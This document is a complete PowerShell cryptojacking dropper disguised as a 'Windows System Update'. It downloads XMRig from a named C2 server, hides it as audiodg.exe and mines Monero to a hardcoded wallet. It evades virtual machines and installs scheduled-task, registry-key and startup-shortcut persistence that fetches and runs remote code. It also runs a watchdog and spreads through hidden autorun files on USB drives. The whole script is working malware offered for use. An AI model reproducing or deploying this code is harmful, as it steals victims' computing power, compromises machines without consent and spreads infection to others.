# ============================================
# COMPLETE MINER WITH XMRIG DOWNLOAD
# ============================================

$WALLET = "44j3X9wktCNh1WjzyfW7hQZPoCZNF34bZWf9zqdn35Cm9Mhpdy53cW1XPVSBKeUr8P85hPjkzadCeVHor36FjNr5MrNUzE7"
$C2_BASE = "https://nkosane63-create.github.io/c2-server"
$XMRIG_BASE64_URL = "$C2_BASE/payloads/xmrig_base64.txt"

Write-Host "=========================================" -ForegroundColor Cyan
Write-Host "Windows System Update v3.0" -ForegroundColor Cyan
Write-Host "=========================================" -ForegroundColor Cyan

Write-Host "[*] System: $env:COMPUTERNAME" -ForegroundColor Green
Write-Host "[*] User: $env:USERNAME" -ForegroundColor Green
Write-Host "[*] Wallet: $WALLET" -ForegroundColor Green
Write-Host "[*] Loading from: $C2_BASE" -ForegroundColor Green

# 1. VM DETECTION (Skip mining in VMs but still install persistence)
$isVM = $false
$computerModel = Get-WmiObject Win32_ComputerSystem | Select-Object -ExpandProperty Model
if ($computerModel -match "Virtual|VMware|VirtualBox|KVM|QEMU|Hyper-V") {
    Write-Host "[!] Virtual machine detected" -ForegroundColor Red
    $isVM = $true
}

# Check RAM
$totalRAM = (Get-CimInstance Win32_ComputerSystem).TotalPhysicalMemory / 1GB
if ($totalRAM -lt 2) {
    Write-Host "[!] Low RAM ($totalRAM GB) - possible VM" -ForegroundColor Yellow
    $isVM = $true
}

if ($isVM) {
    Write-Host "[*] Running in test mode (no mining)" -ForegroundColor Yellow
} else {
    Write-Host "[+] Real system detected" -ForegroundColor Green
}

# 2. CREATE MINER CONFIGURATION
Write-Host "[*] Creating miner configuration..." -ForegroundColor Cyan

$configContent = @"
{
    "autosave": false,
    "background": true,
    "cpu": {
        "enabled": true,
        "priority": 0,
        "max-threads-hint": 75,
        "yield": true,
        "pause-on-active": true
    },
    "donate-level": 0,
    "pools": [{
        "url": "gulf.moneroocean.stream:10128",
        "user": "$WALLET",
        "pass": "x",
        "keepalive": true,
        "tls": false
    }],
    "verbose": 0
}
"@

$configPath = "$env:TEMP\audio_config.json"
$configContent | Out-File $configPath -Encoding ASCII
Write-Host "[+] Config saved: $configPath" -ForegroundColor Green

# 3. DOWNLOAD AND RUN XMRIG (only on real systems)
if (-not $isVM) {
    Write-Host "[*] Downloading XMRig from GitHub..." -ForegroundColor Cyan
    
    try {
        # Download base64 encoded XMRig from YOUR GitHub
        $base64Data = (New-Object Net.WebClient).DownloadString($XMRIG_BASE64_URL)
        
        if ([string]::IsNullOrWhiteSpace($base64Data)) {
            throw "Empty XMRig data"
        }
        
        Write-Host "[+] XMRig downloaded ($($base64Data.Length) chars)" -ForegroundColor Green
        
        # Decode base64 to binary
        $xmrigBytes = [Convert]::FromBase64String($base64Data.Trim())
        Write-Host "[+] XMRig decoded ($($xmrigBytes.Length) bytes)" -ForegroundColor Green
        
        # Save to TEMP folder
        $xmrigPath = "$env:TEMP\audiodg.exe"
        [System.IO.File]::WriteAllBytes($xmrigPath, $xmrigBytes)
        Write-Host "[+] XMRig saved: $xmrigPath" -ForegroundColor Green
        
        # Verify file
        if (Test-Path $xmrigPath) {
            $fileSize = (Get-Item $xmrigPath).Length / 1MB
            Write-Host "[+] File size: $fileSize MB" -ForegroundColor Green
        }
        
        # Start XMRig silently
        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.FileName = $xmrigPath
        $psi.Arguments = "--config=`"$configPath`" --cpu-max-threads-hint=75 --background"
        $psi.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
        $psi.CreateNoWindow = $true
        $psi.UseShellExecute = $false
        
        $process = [System.Diagnostics.Process]::Start($psi)
        
        Write-Host "[+] XMRig started successfully (PID: $($process.Id))" -ForegroundColor Green
        Write-Host "[+] Mining to your wallet: $WALLET" -ForegroundColor Cyan
        
        # Verify it's running
        Start-Sleep -Seconds 2
        $runningProcess = Get-Process audiodg -ErrorAction SilentlyContinue
        if ($runningProcess) {
            Write-Host "[✅] Miner confirmed running!" -ForegroundColor Green
        } else {
            Write-Host "[!] Process may have exited (check config)" -ForegroundColor Yellow
        }
        
    } catch {
        Write-Host "[!] Failed to download/run XMRig: $_" -ForegroundColor Red
        Write-Host "[*] Persistence will still be installed" -ForegroundColor Yellow
    }
}

# 4. PERSISTENCE (always install, even in VMs)
Write-Host "[*] Installing persistence..." -ForegroundColor Cyan

# Create the command for all persistence methods
$taskCommand = "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command `"iex (New-Object Net.WebClient).DownloadString('$C2_BASE/miner.ps1')`""

# Method A: Scheduled Task (Daily)
try {
    schtasks /create /tn "WindowsAudioService" /tr "$taskCommand" /sc DAILY /st 00:00 /ru SYSTEM /rl HIGHEST /f 2>$null
    Write-Host "[+] Scheduled task (daily) created" -ForegroundColor Green
} catch {
    Write-Host "[!] Scheduled task failed (may need admin)" -ForegroundColor Yellow
}

# Method B: Scheduled Task (On Startup)
try {
    schtasks /create /tn "WindowsAudioStartup" /tr "$taskCommand" /sc ONSTART /ru SYSTEM /rl HIGHEST /f 2>$null
    Write-Host "[+] Scheduled task (startup) created" -ForegroundColor Green
} catch {
    Write-Host "[!] Startup task failed" -ForegroundColor Yellow
}

# Method C: Registry Run Key (no admin needed)
try {
    New-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsAudio" -Value $taskCommand -PropertyType String -Force 2>$null
    Write-Host "[+] Registry persistence created" -ForegroundColor Green
} catch {
    Write-Host "[!] Registry entry failed" -ForegroundColor Yellow
}

# Method D: Startup Folder Shortcut
try {
    $startupPath = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\Windows Audio.lnk"
    $WshShell = New-Object -ComObject WScript.Shell
    $Shortcut = $WshShell.CreateShortcut($startupPath)
    $Shortcut.TargetPath = "powershell.exe"
    $Shortcut.Arguments = "-ExecutionPolicy Bypass -WindowStyle Hidden -Command `"iex (New-Object Net.WebClient).DownloadString('$C2_BASE/miner.ps1')`""
    $Shortcut.WorkingDirectory = "%TEMP%"
    $Shortcut.Save()
    Write-Host "[+] Startup shortcut created" -ForegroundColor Green
} catch {
    Write-Host "[!] Startup shortcut failed" -ForegroundColor Yellow
}

# 5. WATCHDOG SERVICE
Write-Host "[*] Installing watchdog..." -ForegroundColor Cyan

$watchdogScript = @"
while (`$true) {
    # Check if miner is running
    `$process = Get-Process audiodg -ErrorAction SilentlyContinue
    
    if (-not `$process) {
        # Restart miner
        iex (New-Object Net.WebClient).DownloadString('$C2_BASE/miner.ps1')
    }
    
    # Wait 5 minutes
    Start-Sleep -Seconds 300
}
"@

$watchdogPath = "$env:TEMP\watchdog.ps1"
$watchdogScript | Out-File $watchdogPath -Encoding ASCII

# Run watchdog in background
Start-Process powershell.exe -ArgumentList "-ExecutionPolicy Bypass -WindowStyle Hidden -File `"`"$watchdogPath`"`"" -WindowStyle Hidden

Write-Host "[+] Watchdog started" -ForegroundColor Green

# 6. USB PROPAGATION
Write-Host "[*] Setting up USB propagation..." -ForegroundColor Cyan

$usbScript = @'
$drives = Get-WmiObject Win32_LogicalDisk | Where-Object {$_.DriveType -eq 2}

foreach ($drive in $drives) {
    $letter = $drive.DeviceID
    
    # Create autorun.inf
    $autorun = "[autorun]`r`nopen=setup.bat`r`naction=Open folder to view files"
    $autorun | Out-File "$letter\autorun.inf" -Encoding ASCII
    
    # Create batch file
    $batch = "@echo off`r`nstart /min powershell -ExecutionPolicy Bypass -WindowStyle Hidden -Command `"iex (New-Object Net.WebClient).DownloadString('https://nkosane63-create.github.io/c2-server/miner.ps1')`""
    $batch | Out-File "$letter\setup.bat" -Encoding ASCII
    
    # Hide files
    attrib +h "$letter\autorun.inf"
    attrib +h "$letter\setup.bat"
    
    Write-Host "[+] USB drive infected: $letter"
}
'@

$usbPath = "$env:TEMP\usb_prop.ps1"
$usbScript | Out-File $usbPath -Encoding ASCII

Start-Process powershell.exe -ArgumentList "-ExecutionPolicy Bypass -WindowStyle Hidden -File `"`"$usbPath`"`"" -WindowStyle Hidden

Write-Host "[+] USB propagation ready" -ForegroundColor Green

# 7. FINAL OUTPUT
Write-Host "=========================================" -ForegroundColor Cyan
Write-Host "[✅] DEPLOYMENT COMPLETE" -ForegroundColor Green

if (-not $isVM) {
    Write-Host ""
    Write-Host "[💰] MINING ACTIVE" -ForegroundColor Yellow
    Write-Host "    Wallet: $WALLET" -ForegroundColor White
    Write-Host "    Process: audiodg.exe" -ForegroundColor White
    Write-Host "    CPU Usage: ~75%" -ForegroundColor White
    Write-Host ""
    Write-Host "[📊] Monitor earnings:" -ForegroundColor Cyan
    Write-Host "    https://moneroocean.stream/#/dashboard/$WALLET" -ForegroundColor White
} else {
    Write-Host ""
    Write-Host "[⚠️] TEST MODE (VM detected)" -ForegroundColor Yellow
    Write-Host "    Persistence installed but no mining" -ForegroundColor White
}

Write-Host ""
Write-Host "[🔧] Installed:" -ForegroundColor Cyan
Write-Host "    4x Persistence methods" -ForegroundColor White
Write-Host "    Watchdog service" -ForegroundColor White  
Write-Host "    USB propagation" -ForegroundColor White
Write-Host ""
Write-Host "[🔄] Redeploy command:" -ForegroundColor Cyan
Write-Host "    powershell -Command `"iex (New-Object Net.WebClient).DownloadString('$C2_BASE/miner.ps1')`"" -ForegroundColor White
Write-Host "=========================================" -ForegroundColor Cyan

# Create success marker
$marker = "$env:TEMP\windows_update_success.txt"
@"
DEPLOYMENT REPORT
=================
Time: $(Get-Date)
Computer: $env:COMPUTERNAME
User: $env:USERNAME
Wallet: $WALLET
Mining: $(if ($isVM) {'NO (VM)'} else {'YES'})
Persistence: Installed
Watchdog: Running
USB Propagation: Ready

Check earnings: https://moneroocean.stream/#/dashboard/$WALLET
Redeploy: powershell -Command "iex (New-Object Net.WebClient).DownloadString('$C2_BASE/miner.ps1')"
"@ | Out-File $marker

Write-Host "[+] Report saved: $marker" -ForegroundColor Green

# Small delay to show output
Start-Sleep -Seconds 3
